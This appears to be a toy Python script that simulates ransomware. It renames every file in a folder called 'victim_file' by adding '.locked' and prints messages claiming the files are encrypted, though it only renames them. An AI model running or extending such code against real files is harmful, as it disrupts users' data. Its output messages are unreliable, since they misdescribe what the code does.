import os

folder = "victim_file"

print("🔓 Ransomware Started...")

for file in os.listdir(folder):
    old_path = os.path.join(folder, file)
    new_path = old_path + ".locked"

    os.rename(old_path, new_path)
    print("Encrypted:", file)

print("❌ All files encrypted!")
